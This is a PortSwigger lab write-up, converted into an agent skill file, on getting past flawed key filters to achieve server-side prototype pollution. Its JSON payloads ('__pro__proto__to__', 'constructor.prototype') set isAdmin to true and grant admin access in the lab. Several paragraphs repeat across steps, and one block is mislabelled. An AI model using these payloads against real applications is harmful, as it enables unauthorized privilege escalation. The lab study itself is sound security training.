---
id: challenge-bypassing-flawed-input-filters-for-server-side-prototype-pollution-74801c
name: Bypassing flawed input filters for server-side prototype pollution
description: Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Bypassing flawed input filters for server-side prototype pollution! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆
category: web
triggers: [bypassing flawed input filters for server-side prototype pol, prototype_pollution, unknown, bypassing, flawed, input, filters, server-side, prototype, pollution]
tools: [burpsuite]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-0b2fd86aa738
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Bypassing flawed input filters for server-side prototype pollution

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-0b2fd86aa738.json` (`TECH-CECECE8571F84A72`)
**Source validation:** `imported`

## When to use

- Bypassing flawed input filters for server-side prototype pollution
- prototype_pollution
- Unknown

## Steps

### 1. Exploitation

Home page: Login as user wiener: In here, we can update our billing and delivery address. Let's try to update it: Burp Suite HTTP history: When we clicked the "Submit" button, it'll send a POST request to /my-account/change-address, with parameter address_line_1, address_line_2, city, postcode, country, sessionId. If there's no error, the response will return a JSON data: Documented artifact: { "username": "wiener", "firstname": "Peter", "lastname": "Wiener", "address_line_1": "Wiener HQ", "address_line_2": "One Wiener Way", "city": "Wienerville", "postcode": "BU1 1RP", "country": "UK", "isAdmin": false }

### 2. Find a prototype pollution source that you can use to add arbitrary properties to the global `Object.prototype`

Now, we can try to add arbitrary properties to the global Object.prototype via prototype pollution: However, it seems like we didn't polluted an arbitrary property? Now, websites often attempt to prevent or patch prototype pollution vulnerabilities by filtering suspicious keys like proto. This key sanitization approach is not a robust long-term solution as there are a number of ways it can potentially be bypassed. For example, an attacker can: Obfuscate the prohibited keywords so they're missed Documented artifact: { "address_line_1": "Wiener HQ", "address_line_2": "One Wiener Way", "city": "Wienerville", "postcode": "BU1 1RP", "country": "UK", "sessionId": "9zO14DRBcrJYKDNyCiBtv9R7Gkf04LMO", "__proto__": { "json spaces": 1 } }

### 3. Find a prototype pollution source that you can use to add arbitrary properties to the global `Object.prototype` (command 2)

Now, we can try to add arbitrary properties to the global Object.prototype via prototype pollution: However, it seems like we didn't polluted an arbitrary property? Now, websites often attempt to prevent or patch prototype pollution vulnerabilities by filtering suspicious keys like proto. This key sanitization approach is not a robust long-term solution as there are a number of ways it can potentially be bypassed. For example, an attacker can: Obfuscate the prohibited keywords so they're missed Documented artifact: { "address_line_1": "Wiener HQ", "address_line_2": "One Wiener Way", "city": "Wienerville", "postcode": "BU1 1RP", "country": "UK", "sessionId": "9zO14DRBcrJYKDNyCiBtv9R7Gkf04LMO", "__pro__proto__to__": { "foo": "bar" } }

### 4. Find a prototype pollution source that you can use to add arbitrary properties to the global `Object.prototype` (command 3)

Now, we can try to add arbitrary properties to the global Object.prototype via prototype pollution: However, it seems like we didn't polluted an arbitrary property? Now, websites often attempt to prevent or patch prototype pollution vulnerabilities by filtering suspicious keys like proto. This key sanitization approach is not a robust long-term solution as there are a number of ways it can potentially be bypassed. For example, an attacker can: Obfuscate the prohibited keywords so they're missed

```bash
myObject.constructor.prototype
```

### 5. Identify a gadget property that you can use to escalate your privileges

In the response result, we see this: The isAdmin property is very interesting to us! What if we can leverage server-side prototype pollution to set that property's value to true?* Nice! We now became an administrator! Let's go to the admin panel and delete user carlos! Documented artifact: { "username": "wiener", "firstname": "Peter", "lastname": "Wiener", "address_line_1": "Wiener HQ", "address_line_2": "One Wiener Way", "city": "Wienerville", "postcode": "BU1 1RP", "country": "UK", "isAdmin": false }

### 6. Identify a gadget property that you can use to escalate your privileges (command 2)

In the response result, we see this: The isAdmin property is very interesting to us! What if we can leverage server-side prototype pollution to set that property's value to true?* Nice! We now became an administrator! Let's go to the admin panel and delete user carlos! Documented artifact: { "address_line_1": "Wiener HQ", "address_line_2": "One Wiener Way", "city": "Wienerville", "postcode": "BU1 1RP", "country": "UK", "sessionId": "9zO14DRBcrJYKDNyCiBtv9R7Gkf04LMO", "constructor": { "prototype": { "isAdmin": true } } }

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
